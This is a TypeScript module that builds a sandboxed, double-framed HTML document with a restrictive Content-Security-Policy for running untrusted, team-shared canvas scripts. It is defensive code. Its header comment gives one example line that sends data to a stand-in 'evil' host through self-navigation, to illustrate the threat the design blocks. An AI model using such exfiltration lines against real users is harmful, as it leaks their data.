// A cast-canvas that carries a script, as the document a frame runs it in.
//
// Conversations sync across a team, so a canvas is untrusted code. It gets the
// whole browser as a drawing surface (DOM, SVG, canvas, WebGL, workers, any
// library from the CDNs below) and nothing else: no reach into codecast, and no
// address of its author's to send anything to. Three layers hold that:
//
//   1. sandbox="allow-scripts" with no same origin: no cookies, no storage, no
//      app DOM, no popups, no forms, no moving the window that frames it.
//   2. The policy: every load goes to a library CDN or our own picture storage.
//   3. A frame inside a frame. A policy does not stop a document from
//      navigating ITSELF (location.href = "https://evil/?" + data), but it does
//      stop a frame it holds from leaving, so the canvas runs in the inner
//      frame and the outer one, ours alone, holds it there. The outer one also
//      relays the few messages a canvas and codecast exchange.
//
// WebRTC ignores the policy in Chrome and Safari alike, so the runtime removes
// it before the canvas's first line (packages/web/lib/liveCanvas/runtime.entry.ts).
//
// Pure strings, used by web (srcdoc) and the phone (the WebView's document).

import { canvasBaseCss } from "./canvasBase";
import { isPageCanvas } from "./isLiveCanvas";
import { CANVAS_CHARTS_SOURCE, CANVAS_RUNTIME_SOURCE } from "./liveCanvasRuntimeSource";
import { injectPageTheme, PAGE_ESCAPE_MESSAGE, PAGE_HEIGHT_MESSAGE, type PageThemeTokens } from "./pageTheme";
import { defuseShadowTemplates } from "./shadowTemplates";

/** An address a canvas asks codecast to open, since the frame cannot. Codecast shows it first (canvasLink.ts). */
export const CANVAS_LINK_MESSAGE = "codecast:canvas-link";

/** codecast asks whether a press put the focus in the canvas; the outer page answers with the same type and `pressed`. */
export const CANVAS_FOCUS_MESSAGE = "codecast:canvas-focus";

/** A canvas's own word that its height follows its frame's. */
export const CANVAS_TIED_MESSAGE = "codecast:canvas-tied";

/** Where a canvas may load libraries, data and fonts from. All serve published packages; none answers to a canvas's author. */
export const CANVAS_CDNS = ["https://cdn.jsdelivr.net", "https://cdnjs.cloudflare.com", "https://unpkg.com", "https://esm.sh"];

const FONT_FACE =
  '@font-face{font-family:"JetBrains Mono";font-weight:100 800;font-display:swap;' +
  'src:local("JetBrains Mono"),url(https://cdn.jsdelivr.net/fontsource/fonts/jetbrains-mono:vf@5/latin-wght-normal.woff2) format("woff2")}';

// Controls sit on the canvas's palette until it styles them itself (:where has no weight).
const LIVE_CSS =
  "body{overflow-wrap:break-word}img,svg,video,canvas{max-width:100%}" +
  ":where(button,select,input,textarea){font:inherit;font-size:12px;color:inherit;accent-color:var(--sol-blue)}" +
  ":where(button,select,textarea,input:not([type=range],[type=checkbox],[type=radio],[type=color])){background:var(--sol-card);border:1px solid color-mix(in srgb,var(--sol-border) 45%,transparent);border-radius:6px;padding:4px 10px}" +
  ":where(button){cursor:pointer}:where(button:hover){background:var(--sol-bg-highlight)}" +
  ".cc-canvas-error{margin:12px 0 0;font-size:12px;color:var(--sol-red);white-space:pre-wrap}";

export function liveCanvasPolicy(imageOrigins: readonly string[]): string {
  const cdns = CANVAS_CDNS.join(" ");
  const pictures = imageOrigins.join(" ");
  return [
    "default-src 'none'",
    `script-src 'unsafe-inline' 'unsafe-eval' blob: ${cdns}`,
    "worker-src blob:",
    `style-src 'unsafe-inline' ${cdns} https://fonts.googleapis.com`,
    `font-src data: ${cdns} https://fonts.gstatic.com`,
    `img-src data: blob: ${cdns} ${pictures}`,
    `media-src data: blob: ${pictures}`,
    `connect-src data: blob: ${cdns}`,
    "frame-src 'none'",
    "object-src 'none'",
    "form-action 'none'",
    "base-uri 'none'",
    "webrtc 'block'",
  ].join("; ");
}

// The outer document's script. The browser counts it as activated only by a
// press inside this frame, never by typing in the app around it, so it is what
// vouches for focus moving in, and keeps a canvas nobody touched from asking for
// a link. A path ("/tasks/ct-42") is
// an address in codecast; alone in the phone's web view, where a path has
// nothing to start from, it goes out in full. Height: a canvas laid out in vh grows each time its frame
// does, without end. The runtime says when that is so, and the frame grows no
// further; a canvas a script sizes to its window shows as the same growth over
// and over, each soon after the frame's own resize.
const RELAY = `(function(){
var host=window.parent,alone=host===window,w=innerWidth,h=innerHeight,resized=0,step=0,loops=0,tied=false;
addEventListener("resize",function(){if(innerWidth===w&&innerHeight!==h)resized=Date.now();w=innerWidth;h=innerHeight;});
addEventListener("message",function(e){
var f=document.querySelector("iframe"),m=e.data,pressed=!!navigator.userActivation&&navigator.userActivation.isActive;if(!f||!m||typeof m!=="object")return;
if(e.source===f.contentWindow){
if(m.type===${JSON.stringify(CANVAS_TIED_MESSAGE)}){tied=true;return;}
if(m.type===${JSON.stringify(PAGE_HEIGHT_MESSAGE)}&&m.height>innerHeight){var by=m.height-innerHeight;loops=by===step&&Date.now()-resized<1000?loops+1:0;step=by;if(tied||loops>=3)return;}
if(m.type===${JSON.stringify(CANVAS_LINK_MESSAGE)}){var to=String(m.href),path=/^\\/(?![\\/\\\\])/.test(to);if(!pressed||!path&&!/^(https?:|mailto:|tel:)/i.test(to))return;if(alone){location.href=(path?"https://codecast.sh":"")+to;return;}}
else if(m.type!==${JSON.stringify(PAGE_HEIGHT_MESSAGE)}&&m.type!==${JSON.stringify(PAGE_ESCAPE_MESSAGE)})return;
if(!alone)host.postMessage(m,"*");
}else if(!alone&&e.source===host&&m.type===${JSON.stringify(CANVAS_FOCUS_MESSAGE)})host.postMessage({type:m.type,pressed:pressed},"*");
else if(!alone&&e.source===host)f.contentWindow.postMessage(m,"*");
});})();`;

const attr = (s: string) => s.replace(/&/g, "&amp;").replace(/"/g, "&quot;");

export interface LiveCanvasOptions {
  /** The colours the reader's app paints with now; later changes arrive as messages. */
  tokens: PageThemeTokens;
  theme: "light" | "dark";
  /** Our own origins a picture may come from. */
  imageOrigins: readonly string[];
  /** Room around a canvas whose frame reaches the edges of the screen. A whole page brings its own. */
  inset?: string;
}

/** The document that runs `code`: ours outside, the canvas in the frame it holds. */
export function buildLiveCanvas(code: string, { tokens, theme, imageOrigins, inset = "0" }: LiveCanvasOptions): string {
  const policy = `<meta charset="utf-8"><meta http-equiv="Content-Security-Policy" content="${attr(liveCanvasPolicy(imageOrigins))}"><meta name="viewport" content="width=device-width, initial-scale=1">`;
  const charts = code.includes("cast-chart") ? `<script>${CANVAS_CHARTS_SOURCE}</script>` : "";
  const body = defuseShadowTemplates(code).html;
  const inner = injectPageTheme(
    `<!doctype html><html data-codecast-theme="${theme}"><head>${policy}<script>${CANVAS_RUNTIME_SOURCE}</script>${charts}<style>${FONT_FACE}${canvasBaseCss("html")}${LIVE_CSS}${isPageCanvas(code) ? "" : `body{margin:0;padding:${inset}}`}</style></head><body>${body}</body></html>`,
    tokens,
  );
  return `<!doctype html><html><head>${policy}<style>html,body{margin:0;height:100%;overflow:hidden;background:transparent}iframe{display:block;border:0;width:100%;height:100%}</style></head><body><script>${RELAY}</script><iframe sandbox="allow-scripts" title="Canvas" srcdoc="${attr(inner)}"></iframe></body></html>`;
}
